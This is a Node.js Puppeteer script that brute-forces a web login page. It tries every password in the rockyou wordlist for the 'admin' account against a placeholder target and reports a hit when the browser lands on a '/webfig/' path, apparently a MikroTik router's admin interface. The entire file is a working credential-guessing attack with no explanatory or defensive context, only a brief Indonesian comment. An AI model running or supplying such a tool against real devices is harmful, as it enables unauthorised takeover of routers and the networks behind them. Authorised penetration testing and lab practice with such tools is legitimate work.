const puppeteer = require('puppeteer');
const fs = require('fs');
const target = 'http://Target_Ip';
const user = 'admin';
const pwfile = '/usr/share/wordlists/rockyou.txt';
const passwords = fs.readFileSync(pwfile, 'utf8').split('\n').filter(Boolean);

(async () => {
  const browser = await puppeteer.launch({ headless: true, args: ['--no-sandbox'] });
  const page = await browser.newPage();

  for (let pw of passwords) {
    try {
      await page.goto(target, { waitUntil: 'networkidle2', timeout: 10000 });
      await page.evaluate((u,p) => {
        document.getElementById('name').value = u;
        document.getElementById('password').value = p;
        document.getElementById('login').dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
      }, user, pw);

      // delay untuk redirect
      await page.waitForTimeout(1500);
      const url = page.url();
      if (url.includes('/webfig/')) {
        console.log(`[+] FOUND -> ${user}:${pw}`);
        await browser.close();
        process.exit(0);
      }
    } catch (e) {
      // ignore timeout/errors
    }
  }

  console.log("[-] Not found.");
  await browser.close();
})();
